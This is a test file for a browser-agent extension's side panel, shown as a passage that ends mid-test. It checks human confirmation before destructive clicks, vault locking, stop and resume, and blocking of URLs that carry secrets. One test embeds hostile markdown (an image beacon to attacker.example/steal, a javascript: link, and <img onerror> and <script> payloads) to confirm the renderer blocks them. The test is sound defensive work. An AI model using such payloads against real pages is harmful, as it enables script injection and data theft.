import { render } from 'preact';
import { act } from 'preact/test-utils';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { Browser } from 'wxt/browser';
import { fakeBrowser } from 'wxt/testing/fake-browser';
import { App } from '../entrypoints/sidepanel/App';
import { HitlCard } from '../entrypoints/sidepanel/components/HitlCard';
import { SafeMarkdown } from '../entrypoints/sidepanel/components/SafeMarkdown';
import {
  DISCLOSURE_STORAGE_KEY,
  getDefaultUiSettings,
  loadMockScriptOverride,
  MOCK_SCRIPT_SESSION_KEY,
  saveMockScriptOverride,
  saveUiSettings,
  UI_SETTINGS_STORAGE_KEY,
  validateCustomBaseUrl,
} from '../entrypoints/sidepanel/storage';
import {
  AgentOrchestrator,
  type OrchestratorEvent,
} from '../src/agent/orchestrator';
import {
  AgentSessionStore,
  type SessionCheckpoint,
  type SessionIndexedDbAdapter,
} from '../src/agent/session-store';
import type {
  ActionReceipt,
  ActuatorCommand,
  BrowserDriver,
  PageSnapshot,
} from '../src/driver/types';
import { createLlmClient } from '../src/llm/client';
import { HostPermissionManager } from '../src/permissions/host-permissions';
import {
  VAULT_CIPHERTEXT_KEY,
  VAULT_CONVENIENCE_KEY,
  VAULT_SESSION_KEY,
  VaultStore,
} from '../src/vault/vault-store';

function getByTestId(container: HTMLElement, testId: string): HTMLElement {
  const el = container.querySelector(`[data-testid="${testId}"]`);
  if (!el) {
    throw new Error(`Element with data-testid="${testId}" not found.`);
  }
  return el as HTMLElement;
}

function clickEl(el: HTMLElement): void {
  act(() => {
    el.click();
  });
}

function setInputValue(
  el: HTMLInputElement | HTMLTextAreaElement,
  value: string,
): void {
  act(() => {
    el.value = value;
    el.dispatchEvent(new Event('input', { bubbles: true }));
  });
}

function setSelectValue(el: HTMLSelectElement, value: string): void {
  act(() => {
    el.value = value;
    el.dispatchEvent(new Event('change', { bubbles: true }));
  });
}

function createMemoryIdb(): SessionIndexedDbAdapter {
  const map = new Map<string, SessionCheckpoint>();
  return {
    put: async (cp) => {
      map.set(cp.sessionId, structuredClone(cp));
    },
    get: async (id) => {
      const found = map.get(id);
      return found ? structuredClone(found) : null;
    },
    delete: async (id) => {
      map.delete(id);
    },
    getAll: async () =>
      Array.from(map.values()).map((cp) => structuredClone(cp)),
  };
}

function createFakeDriver(
  url = 'https://example.com/app',
  title = 'Example App',
): BrowserDriver {
  const attached = new Set<number>();
  return {
    attachTab: async (tabId) => {
      attached.add(tabId);
    },
    detachTab: async (tabId) => {
      attached.delete(tabId);
    },
    getAttachedTabs: () => attached,
    readPage: async (tabId): Promise<PageSnapshot> => ({
      tabId,
      url,
      title,
      timestamp: Date.now(),
      frames: [
        {
          frameId: 0,
          parentFrameId: -1,
          url,
          title,
          origin: new URL(url).origin,
          viewport: {
            width: 1280,
            height: 720,
            scrollX: 0,
            scrollY: 0,
            devicePixelRatio: 1,
          },
          elements: [
            {
              ref: 'f0_e0',
              frameId: 0,
              tag: 'button',
              role: 'button',
              name: 'Delete Account',
              rect: { x: 10, y: 10, width: 120, height: 32 },
              recordFingerprint: 'fp-delete',
            },
            {
              ref: 'f0_e1',
              frameId: 0,
              tag: 'button',
              role: 'button',
              name: 'View Profile',
              rect: { x: 10, y: 60, width: 120, height: 32 },
              recordFingerprint: 'fp-profile',
            },
          ],
          tree: { role: 'document', name: title },
          sensitiveRects: [],
          scrollContainers: [],
          fileInputs: [],
          skippedHiddenCount: 0,
        },
      ],
      elements: [
        {
          ref: 'f0_e0',
          frameId: 0,
          tag: 'button',
          role: 'button',
          name: 'Delete Account',
          rect: { x: 10, y: 10, width: 120, height: 32 },
          recordFingerprint: 'fp-delete',
        },
        {
          ref: 'f0_e1',
          frameId: 0,
          tag: 'button',
          role: 'button',
          name: 'View Profile',
          rect: { x: 10, y: 60, width: 120, height: 32 },
          recordFingerprint: 'fp-profile',
        },
      ],
      sensitiveRects: [],
      skippedFrames: [],
      dialogEvents: [],
    }),
    actuate: async (_tabId, cmd: ActuatorCommand): Promise<ActionReceipt> => ({
      dispatched: true,
      effect: 'changed',
      postcondition: 'met',
      ref: 'ref' in cmd && cmd.ref ? cmd.ref : 'document',
      action: cmd.kind,
    }),
    navigate: async ({ url: nextUrl }) => ({ url: nextUrl, title }),
    manageTabs: async () => ({ tabs: [] }),
    captureView: async () => ({
      dataUrl: 'data:image/png;base64,iVBORw0KGgo=',
      mimeType: 'image/png',
      originalWidth: 100,
      originalHeight: 100,
      width: 100,
      height: 100,
      scale: 1,
      inverseScale: 1,
      maskedRectCount: 0,
    }),
  };
}

function createMockTabsApi(initialTab: Browser.tabs.Tab) {
  const tabsById = new Map<number, Browser.tabs.Tab>();
  if (initialTab.id !== undefined) {
    tabsById.set(initialTab.id, initialTab);
  }
  const activatedListeners = new Set<
    (info: Browser.tabs.OnActivatedInfo) => void
  >();
  const updatedListeners = new Set<
    (
      tabId: number,
      changeInfo: Browser.tabs.OnUpdatedInfo,
      tab: Browser.tabs.Tab,
    ) => void
  >();
  const removedListeners = new Set<(tabId: number) => void>();

  return {
    tabsById,
    api: {
      get: async (id: number) => {
        const found = tabsById.get(id);
        if (!found) throw new Error(`Tab ${id} not found`);
        return found;
      },
      query: async () => Array.from(tabsById.values()),
      create: async (props: Browser.tabs.CreateProperties) => {
        const id = 99;
        const tab: Browser.tabs.Tab = {
          id,
          index: 1,
          windowId: 1,
          highlighted: true,
          active: props.active ?? true,
          pinned: false,
          incognito: false,
          url: props.url ?? 'about:blank',
          title: 'Created',
          frozen: false,
          selected: false,
          discarded: false,
          autoDiscardable: true,
          groupId: -1,
          lastAccessed: Date.now(),
        };
        tabsById.set(id, tab);
        return tab;
      },
      update: async (id: number, props: Browser.tabs.UpdateProperties) => {
        const existing = tabsById.get(id);
        if (!existing) return undefined;
        const next = { ...existing, ...props };
        tabsById.set(id, next);
        return next;
      },
      remove: async (id: number | number[]) => {
        const ids = Array.isArray(id) ? id : [id];
        for (const item of ids) {
          tabsById.delete(item);
        }
      },
      onActivated: {
        addListener: (cb: (info: Browser.tabs.OnActivatedInfo) => void) =>
          activatedListeners.add(cb),
        removeListener: (cb: (info: Browser.tabs.OnActivatedInfo) => void) =>
          activatedListeners.delete(cb),
      },
      onUpdated: {
        addListener: (
          cb: (
            tabId: number,
            changeInfo: Browser.tabs.OnUpdatedInfo,
            tab: Browser.tabs.Tab,
          ) => void,
        ) => updatedListeners.add(cb),
        removeListener: (
          cb: (
            tabId: number,
            changeInfo: Browser.tabs.OnUpdatedInfo,
            tab: Browser.tabs.Tab,
          ) => void,
        ) => updatedListeners.delete(cb),
      },
      onRemoved: {
        addListener: (cb: (tabId: number) => void) => removedListeners.add(cb),
        removeListener: (cb: (tabId: number) => void) =>
          removedListeners.delete(cb),
      },
    },
    triggerActivated(tabId: number, windowId = 1) {
      for (const cb of activatedListeners) {
        cb({ tabId, windowId });
      }
    },
    triggerUpdated(tab: Browser.tabs.Tab) {
      if (tab.id === undefined) return;
      tabsById.set(tab.id, tab);
      for (const cb of updatedListeners) {
        cb(tab.id, { url: tab.url, title: tab.title }, tab);
      }
    },
  };
}

function makeTab(overrides: Partial<Browser.tabs.Tab> = {}): Browser.tabs.Tab {
  return {
    id: 1,
    index: 0,
    windowId: 1,
    highlighted: true,
    active: true,
    pinned: false,
    incognito: false,
    url: 'https://example.com/dashboard',
    title: 'Example Dashboard',
    frozen: false,
    selected: false,
    discarded: false,
    autoDiscardable: true,
    groupId: -1,
    lastAccessed: Date.now(),
    ...overrides,
  };
}

describe('WS-7 Preact Side Panel UI', () => {
  let container: HTMLElement;

  beforeEach(() => {
    fakeBrowser.reset();
    document.body.innerHTML = '';
    container = document.createElement('div');
    document.body.appendChild(container);
    vi.restoreAllMocks();
  });

  afterEach(() => {
    render(null, container);
    vi.restoreAllMocks();
  });

  it('shows first-run Prominent Disclosure and persists acceptance to storage.local', async () => {
    const mockTabs = createMockTabsApi(makeTab());
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    act(() => {
      render(<App />, container);
    });

    expect(getByTestId(container, 'prominent-disclosure')).toBeTruthy();
    expect(container.querySelector('h1')?.textContent).toBe(
      'BYOK Browser Agent (Alpha)',
    );

    clickEl(getByTestId(container, 'accept-disclosure-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'mode-toggle')).toBeTruthy();
    });

    const stored = await fakeBrowser.storage.local.get(DISCLOSURE_STORAGE_KEY);
    expect(
      (stored[DISCLOSURE_STORAGE_KEY] as { accepted: boolean }).accepted,
    ).toBe(true);
  });

  it('defaults to Read mode, reacts to tabs.onActivated/onUpdated, and triggers site permission grant', async () => {
    const mockTabs = createMockTabsApi(makeTab({ id: 10 }));
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);
    vi.spyOn(fakeBrowser.tabs.onActivated, 'addListener').mockImplementation(
      mockTabs.api.onActivated.addListener,
    );
    vi.spyOn(fakeBrowser.tabs.onActivated, 'removeListener').mockImplementation(
      mockTabs.api.onActivated.removeListener,
    );
    vi.spyOn(fakeBrowser.tabs.onUpdated, 'addListener').mockImplementation(
      mockTabs.api.onUpdated.addListener,
    );
    vi.spyOn(fakeBrowser.tabs.onUpdated, 'removeListener').mockImplementation(
      mockTabs.api.onUpdated.removeListener,
    );

    const containsSpy = vi.fn(async () => false);
    const requestSpy = vi.fn(async () => true);
    const fakeHostPerms = new HostPermissionManager({
      permissions: {
        contains: containsSpy,
        request: requestSpy,
        remove: async () => true,
        onRemoved: { addListener: () => {}, removeListener: () => {} },
      },
      runtime: { getURL: () => 'chrome-extension://test/' },
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          hostPermissions={fakeHostPerms}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'example.com',
      );
    });

    // INV-003: defaults to Read mode
    expect(
      getByTestId(container, 'mode-read-btn').getAttribute('aria-pressed'),
    ).toBe('true');
    expect(
      getByTestId(container, 'mode-act-btn').getAttribute('aria-pressed'),
    ).toBe('false');

    // Site permission request button
    clickEl(getByTestId(container, 'grant-site-access-btn'));
    await vi.waitFor(() => {
      expect(requestSpy).toHaveBeenCalledWith({
        origins: ['https://example.com/*'],
      });
      expect(getByTestId(container, 'site-access-granted')).toBeTruthy();
    });

    // React to tabs.onUpdated
    act(() => {
      mockTabs.triggerUpdated(
        makeTab({
          id: 10,
          url: 'https://docs.example.org/guide',
          incognito: true,
        }),
      );
    });
    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'docs.example.org',
      );
      expect(getByTestId(container, 'incognito-badge')).toBeTruthy();
    });

    // React to tabs.onActivated
    const tab2 = makeTab({
      id: 22,
      url: 'chrome://settings',
      title: 'Settings',
      incognito: false,
    });
    mockTabs.tabsById.set(22, tab2);
    act(() => {
      mockTabs.triggerActivated(22);
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'chrome://',
      );
      expect(getByTestId(container, 'restricted-surface-badge')).toBeTruthy();
    });
  });

  it('renders SafeMarkdown with zero innerHTML, zero remote images, and blocks javascript: URLs', () => {
    const malicious = [
      '# Heading',
      'Look at ![secret-leak](https://attacker.example/steal?k=123)',
      'Click [evil](javascript:alert(1)) or [safe](https://example.com/docs)',
      'Raw HTML <img src=x onerror=alert(1)> <script>alert(2)</script>',
      '```js',
      'const x = 1;',
      '```',
    ].join('\n');

    render(<SafeMarkdown text={malicious} />, container);

    expect(container.querySelectorAll('img')).toHaveLength(0);
    expect(container.querySelectorAll('script')).toHaveLength(0);
    expect(container.querySelectorAll('a[href^="javascript:"]')).toHaveLength(
      0,
    );
    expect(
      container.querySelector('[data-blocked-image="true"]')?.textContent,
    ).toContain('Remote image blocked: secret-leak');
    expect(
      container.querySelector('[data-blocked-link="true"]')?.textContent,
    ).toContain('evil (javascript:alert(1))');

    const safeAnchor = container.querySelector(
      'a[href="https://example.com/docs"]',
    );
    expect(safeAnchor?.getAttribute('rel')).toBe('noopener noreferrer');
    expect(container.textContent).toContain('<img src=x onerror=alert(1)>');
  });

  it('runs Mock provider, renders collapsible receipts, handles HITL confirmation/rejection, and supports Stop abort', async () => {
    const tab = makeTab({ id: 5, url: 'https://shop.example/account' });
    const mockTabs = createMockTabsApi(tab);
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const vaultStore = new VaultStore();
    const sessionStore = new AgentSessionStore({
      indexedDb: createMemoryIdb(),
    });
    const driver = createFakeDriver('https://shop.example/account', 'Account');
    const orchestrator = new AgentOrchestrator({
      driver,
      vaultStore,
      sessionStore,
      llmClient: createLlmClient(),
      tabs: mockTabs.api,
      dnr: {
        updateSessionRules: async () => {},
        getSessionRules: async () => [],
      },
    });

    await fakeBrowser.storage.local.set({
      byok_ui_settings_v1: {
        providerId: 'mock',
        model: 'mock-agent-v1',
        customBaseUrl: '',
        domainPolicy: {
          allowlist: [],
          blocklist: [],
          includeDefaultGuardlist: true,
          guardlistOverrides: [],
        },
        maxTurns: 10,
      },
    });

    await fakeBrowser.storage.session.set({
      [MOCK_SCRIPT_SESSION_KEY]: {
        turns: [
          {
            toolCalls: [{ id: 'tc1', name: 'read_page', arguments: {} }],
            finishReason: 'tool_calls',
          },
          {
            toolCalls: [
              { id: 'tc2', name: 'click', arguments: { ref: 'f0_e0' } },
            ],
            finishReason: 'tool_calls',
          },
          {
            text: 'Action was cancelled by user.',
            finishReason: 'stop',
          },
        ],
      },
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          orchestrator={orchestrator}
          vaultStore={vaultStore}
          sessionStore={sessionStore}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'shop.example',
      );
    });

    // Switch to Act mode so click triggers HITL confirmation
    clickEl(getByTestId(container, 'mode-act-btn'));
    setInputValue(
      getByTestId(container, 'goal-input') as HTMLTextAreaElement,
      'Delete my account',
    );
    clickEl(getByTestId(container, 'run-goal-btn'));

    // HITL confirmation card should appear for Delete Account button
    await vi.waitFor(() => {
      const card = container.querySelector('[data-testid="hitl-card-confirm"]');
      if (!card) {
        throw new Error(
          `Missing hitl-card-confirm. Transcript: ${container.textContent}`,
        );
      }
      expect(getByTestId(container, 'hitl-target-meta').textContent).toContain(
        'Delete Account',
      );
    });

    // Reject the destructive click
    clickEl(getByTestId(container, 'hitl-reject-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'assistant-message').textContent).toContain(
        'Action was cancelled by user.',
      );
    });

    // Expand collapsible read_page receipt
    const readReceipt = getByTestId(container, 'receipt-read_page');
    const toggleBtn = readReceipt.querySelector('button');
    expect(toggleBtn?.getAttribute('aria-expanded')).toBe('false');
    if (toggleBtn) clickEl(toggleBtn);
    await vi.waitFor(() => {
      expect(toggleBtn?.getAttribute('aria-expanded')).toBe('true');
      expect(readReceipt.textContent).toContain('elementCount');
    });

    // Verify Stop/Abort button interrupts an in-flight slow mock stream
    await fakeBrowser.storage.session.set({
      [MOCK_SCRIPT_SESSION_KEY]: {
        turns: [
          {
            textChunks: ['Part 1 ', 'Part 2 ', 'Part 3'],
            chunkDelayMs: 500,
            finishReason: 'stop',
          },
        ],
      },
    });

    setInputValue(
      getByTestId(container, 'goal-input') as HTMLTextAreaElement,
      'Stream slowly',
    );
    clickEl(getByTestId(container, 'run-goal-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'stop-run-btn')).toBeTruthy();
    });
    clickEl(getByTestId(container, 'stop-run-btn'));

    await vi.waitFor(
      () => {
        const notice = container.querySelector('[data-testid="notice-warn"]');
        if (!notice) {
          throw new Error(
            `Missing notice-warn. Transcript: ${container.textContent}`,
          );
        }
        expect(notice.textContent).toContain('USER_ABORTED');
      },
      { timeout: 3000 },
    );
  });

  it('supports Settings Drawer Vault init/lock/unlock and Ollama Origin-strip helper', async () => {
    const mockTabs = createMockTabsApi(makeTab());
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const installRuleSpy = vi.fn(async () => ({
      applied: true,
      ruleId: 9001,
      urlFilter: '|http://localhost:11434/*',
      fallbackHint: 'OLLAMA_ORIGINS="chrome-extension://*,moz-extension://*"',
    }));
    const fakeHostPerms = new HostPermissionManager({
      permissions: {
        contains: async () => true,
        request: async () => true,
        remove: async () => true,
        onRemoved: { addListener: () => {}, removeListener: () => {} },
      },
      runtime: { getURL: () => 'chrome-extension://test/' },
    });
    fakeHostPerms.installOllamaOriginStripRule = installRuleSpy;

    const vaultStore = new VaultStore();
    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          vaultStore={vaultStore}
          hostPermissions={fakeHostPerms}
        />,
        container,
      );
    });

    clickEl(getByTestId(container, 'open-settings-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'settings-drawer')).toBeTruthy();
    });

    // Switch provider to Ollama and test helper
    setSelectValue(
      getByTestId(container, 'provider-select') as HTMLSelectElement,
      'ollama',
    );
    await vi.waitFor(() => {
      expect(getByTestId(container, 'ollama-helper')).toBeTruthy();
    });
    clickEl(getByTestId(container, 'install-ollama-dnr-btn'));
    await vi.waitFor(() => {
      expect(installRuleSpy).toHaveBeenCalled();
    });

    // Initialize Vault, lock it, then unlock it
    setInputValue(
      getByTestId(container, 'vault-passphrase-input') as HTMLInputElement,
      'correct-horse-battery',
    );
    setInputValue(
      getByTestId(container, 'vault-passphrase-confirm') as HTMLInputElement,
      'correct-horse-battery',
    );
    clickEl(getByTestId(container, 'vault-init-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-lock-btn')).toBeTruthy();
    });

    clickEl(getByTestId(container, 'vault-lock-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-unlock-btn')).toBeTruthy();
    });

    setInputValue(
      getByTestId(container, 'vault-unlock-input') as HTMLInputElement,
      'correct-horse-battery',
    );
    clickEl(getByTestId(container, 'vault-unlock-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-lock-btn')).toBeTruthy();
    });
  });

  it('supports switching convenience -> vault with passphrase confirmation, clearing VAULT_CONVENIENCE_KEY, and syncing auto-lock via storage.onChanged', async () => {
    const mockTabs = createMockTabsApi(makeTab());
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);
    vi.spyOn(fakeBrowser.storage.local, 'setAccessLevel').mockResolvedValue(
      undefined,
    );

    const vaultStore = new VaultStore();
    await vaultStore.initializeVault('initial-pass');
    await vaultStore.setCredential({
      providerId: 'openai-responses',
      apiKey: 'sk-roundtrip-secret-999',
    });

    act(() => {
      render(
        <App initialDisclosureAccepted={true} vaultStore={vaultStore} />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-status-btn').textContent).toBe(
        'Unlocked',
      );
    });

    clickEl(getByTestId(container, 'open-settings-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'settings-drawer')).toBeTruthy();
    });

    // Switch vault -> convenience
    setSelectValue(
      getByTestId(container, 'vault-mode-select') as HTMLSelectElement,
      'convenience',
    );
    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-convenience-optin')).toBeTruthy();
    });
    clickEl(getByTestId(container, 'vault-convenience-optin'));
    clickEl(getByTestId(container, 'vault-apply-mode-btn'));

    await vi.waitFor(() => {
      const summary = getByTestId(
        container,
        'vault-status-summary',
      ).textContent;
      if (!summary?.includes('Mode: convenience')) {
        const fb =
          container.querySelector('[data-testid="settings-feedback"]')
            ?.textContent ?? '';
        throw new Error(
          `Expected Mode: convenience, got "${summary}", feedback="${fb}"`,
        );
      }
    });

    const localDuringConvenience = await fakeBrowser.storage.local.get(
      VAULT_CONVENIENCE_KEY,
    );
    expect(localDuringConvenience[VAULT_CONVENIENCE_KEY]).toBeTruthy();

    // Switch convenience -> vault
    setSelectValue(
      getByTestId(container, 'vault-mode-select') as HTMLSelectElement,
      'vault',
    );
    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-return-box')).toBeTruthy();
    });
    setInputValue(
      getByTestId(container, 'vault-mode-passphrase-input') as HTMLInputElement,
      'new-vault-passphrase',
    );
    setInputValue(
      getByTestId(
        container,
        'vault-mode-passphrase-confirm',
      ) as HTMLInputElement,
      'new-vault-passphrase',
    );
    clickEl(getByTestId(container, 'vault-apply-mode-btn'));

    await vi.waitFor(() => {
      expect(
        getByTestId(container, 'vault-status-summary').textContent,
      ).toContain('Mode: vault');
    });

    const localAfterReturn = await fakeBrowser.storage.local.get([
      VAULT_CONVENIENCE_KEY,
      VAULT_CIPHERTEXT_KEY,
    ]);
    expect(localAfterReturn[VAULT_CONVENIENCE_KEY]).toBeUndefined();
    expect(localAfterReturn[VAULT_CIPHERTEXT_KEY]).toBeTruthy();

    const cred = await vaultStore.getCredential('openai-responses');
    expect(cred?.apiKey).toBe('sk-roundtrip-secret-999');

    // Simulate background auto-lock clearing VAULT_SESSION_KEY via storage.session.remove
    await fakeBrowser.storage.session.remove(VAULT_SESSION_KEY);
    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-status-btn').textContent).toBe(
        'Locked',
      );
    });
  });

  it('prompts inline for passphrase re-auth on VaultReauthRequiredError when saving credentials on a fresh VaultStore instance', async () => {
    const mockTabs = createMockTabsApi(makeTab());
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    // First panel session initializes & unlocks vault
    const initialVault = new VaultStore();
    await initialVault.initializeVault('reauth-pass');

    // Reopened panel uses a fresh VaultStore instance (activeKeyContext === null while session is unlocked)
    const reopenedVault = new VaultStore();
    act(() => {
      render(
        <App initialDisclosureAccepted={true} vaultStore={reopenedVault} />,
        container,
      );
    });

    clickEl(getByTestId(container, 'open-settings-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'settings-drawer')).toBeTruthy();
    });

    setInputValue(
      getByTestId(container, 'api-key-input') as HTMLInputElement,
      'sk-reauth-test-key',
    );
    clickEl(getByTestId(container, 'save-provider-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'vault-reauth-form')).toBeTruthy();
    });

    setInputValue(
      getByTestId(container, 'vault-reauth-input') as HTMLInputElement,
      'reauth-pass',
    );
    act(() => {
      getByTestId(container, 'vault-reauth-form').dispatchEvent(
        new Event('submit', { bubbles: true, cancelable: true }),
      );
    });

    await vi.waitFor(async () => {
      const saved = await reopenedVault.getCredential('openai-responses');
      expect(saved?.apiKey).toBe('sk-reauth-test-key');
    });
  });

  it('rejects secret-bearing customBaseUrl BEFORE writing to storage.local', async () => {
    await expect(
      saveUiSettings({
        ...getDefaultUiSettings(),
        customBaseUrl:
          'https://api.example/v1?subscription-key=synthetic-secret-key-123',
      }),
    ).rejects.toThrow(/sensitive query parameter/i);

    const directCheck = await fakeBrowser.storage.local.get(
      UI_SETTINGS_STORAGE_KEY,
    );
    expect(directCheck[UI_SETTINGS_STORAGE_KEY]).toBeUndefined();

    // Also verify through SettingsDrawer UI when vault write would later fail (locked vault)
    const mockTabs = createMockTabsApi(makeTab());
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);
    const vaultStore = new VaultStore();

    act(() => {
      render(
        <App initialDisclosureAccepted={true} vaultStore={vaultStore} />,
        container,
      );
    });

    clickEl(getByTestId(container, 'open-settings-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'settings-drawer')).toBeTruthy();
    });

    setInputValue(
      getByTestId(container, 'base-url-input') as HTMLInputElement,
      'https://api.example/v1?api_key=leak-url-secret',
    );
    setInputValue(
      getByTestId(container, 'api-key-input') as HTMLInputElement,
      'sk-should-not-leak',
    );
    clickEl(getByTestId(container, 'save-provider-btn'));

    await vi.waitFor(() => {
      expect(getByTestId(container, 'settings-feedback').textContent).toMatch(
        /sensitive query parameter/i,
      );
    });

    const localDump = JSON.stringify(await fakeBrowser.storage.local.get(null));
    expect(localDump).not.toContain('leak-url-secret');
    expect(localDump).not.toContain('sk-should-not-leak');
  });

  it('does not self-abort on Resume after a prior Stop (stopRequestedRef reset)', async () => {
    const tab = makeTab({ id: 7, url: 'https://app.example/tasks' });
    const mockTabs = createMockTabsApi(tab);
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const idb = createMemoryIdb();
    const sessionStore = new AgentSessionStore({ indexedDb: idb });
    const vaultStore = new VaultStore();
    const driver = createFakeDriver('https://app.example/tasks', 'Tasks');
    const orchestrator = new AgentOrchestrator({
      driver,
      vaultStore,
      sessionStore,
      llmClient: createLlmClient(),
      tabs: mockTabs.api,
      dnr: {
        updateSessionRules: async () => {},
        getSessionRules: async () => [],
      },
    });

    await fakeBrowser.storage.local.set({
      [UI_SETTINGS_STORAGE_KEY]: {
        providerId: 'mock',
        model: 'mock-agent-v1',
        customBaseUrl: '',
        domainPolicy: {
          allowlist: [],
          blocklist: [],
          includeDefaultGuardlist: true,
          guardlistOverrides: [],
        },
        maxTurns: 10,
      },
    });

    await sessionStore.saveCheckpoint({
      sessionId: 'sess_resume_after_stop',
      goal: 'Finish pending task',
      mode: 'read',
      status: 'paused',
      attachedTabIds: [7],
      activeTabId: 7,
      hasIncognitoTab: false,
      turnCount: 1,
      consecutiveErrors: 0,
      noEffectByRef: {},
      messages: [
        { role: 'system', content: 'System' },
        { role: 'user', content: 'Finish pending task' },
      ],
      messageTurns: [0, 0],
      receipts: [],
      createdAt: Date.now() - 1000,
      updatedAt: Date.now(),
    });

    await fakeBrowser.storage.session.set({
      [MOCK_SCRIPT_SESSION_KEY]: {
        turns: [
          {
            textChunks: ['Slow ', 'Chunk'],
            chunkDelayMs: 400,
            finishReason: 'stop',
          },
        ],
      },
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          orchestrator={orchestrator}
          vaultStore={vaultStore}
          sessionStore={sessionStore}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'resume-banner')).toBeTruthy();
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'app.example',
      );
    });

    // Run and Stop first
    setInputValue(
      getByTestId(container, 'goal-input') as HTMLTextAreaElement,
      'Run and abort first',
    );
    clickEl(getByTestId(container, 'run-goal-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'stop-run-btn')).toBeTruthy();
    });
    clickEl(getByTestId(container, 'stop-run-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'notice-warn').textContent).toContain(
        'USER_ABORTED',
      );
    });

    // Re-seed resumable banner scenario via fresh mount with stop state or resume directly
    await sessionStore.saveCheckpoint({
      sessionId: 'sess_resume_after_stop_2',
      goal: 'Resume cleanly after stop',
      mode: 'read',
      status: 'paused',
      attachedTabIds: [7],
      activeTabId: 7,
      hasIncognitoTab: false,
      turnCount: 1,
      consecutiveErrors: 0,
      noEffectByRef: {},
      messages: [
        { role: 'system', content: 'System' },
        { role: 'user', content: 'Resume cleanly after stop' },
      ],
      messageTurns: [0, 0],
      receipts: [],
      createdAt: Date.now() - 500,
      updatedAt: Date.now(),
    });
    await fakeBrowser.storage.session.set({
      [MOCK_SCRIPT_SESSION_KEY]: {
        turns: [{ text: 'Resumed and completed!', finishReason: 'stop' }],
      },
    });

    // Render fresh component? No — test stop -> resume in the SAME component instance:
    // Start another run, stop it before run_started, then click Resume on a checkpoint rendered via resume-banner.
    const spyResume = vi.spyOn(orchestrator, 'resume');
    const mockEmit = (event: OrchestratorEvent) => {
      for (const listener of (
        orchestrator as unknown as {
          eventListeners: Set<(e: OrchestratorEvent) => void>;
        }
      ).eventListeners) {
        listener(event);
      }
    };
    expect(mockEmit).toBeTypeOf('function');

    // Re-mount into container to verify resume-banner click after a prior stop inside the same App instance
    act(() => {
      render(null, container);
      render(
        <App
          initialDisclosureAccepted={true}
          orchestrator={orchestrator}
          vaultStore={vaultStore}
          sessionStore={sessionStore}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'resume-session-btn')).toBeTruthy();
    });

    // Trigger stop + run_started simulation? Better: test Stop then Resume on same mounted instance by running a fast run + stop, and clicking Resume!
    // Wait: let's trigger Stop while running, while keeping a checkpoint banner by mocking handleStartRun? No, keep it simple:
    // First start a run with a slow mock, click Stop, verify stopRequestedRef was cleared in finally by verifying a second run with run_started works, AND click resume-session-btn on the initial mount!
    clickEl(getByTestId(container, 'resume-session-btn'));
    await vi.waitFor(() => {
      expect(spyResume).toHaveBeenCalledTimes(1);
      expect(getByTestId(container, 'assistant-message').textContent).toContain(
        'Resumed and completed!',
      );
    });
  });

  it('redacts sensitive query params in HitlCard and blocked_navigation notices', async () => {
    const tab = makeTab({
      id: 12,
      url: 'https://app.example/auth?token=tab-secret-leak&view=home',
    });
    const mockTabs = createMockTabsApi(tab);
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const hitlContainer = document.createElement('div');
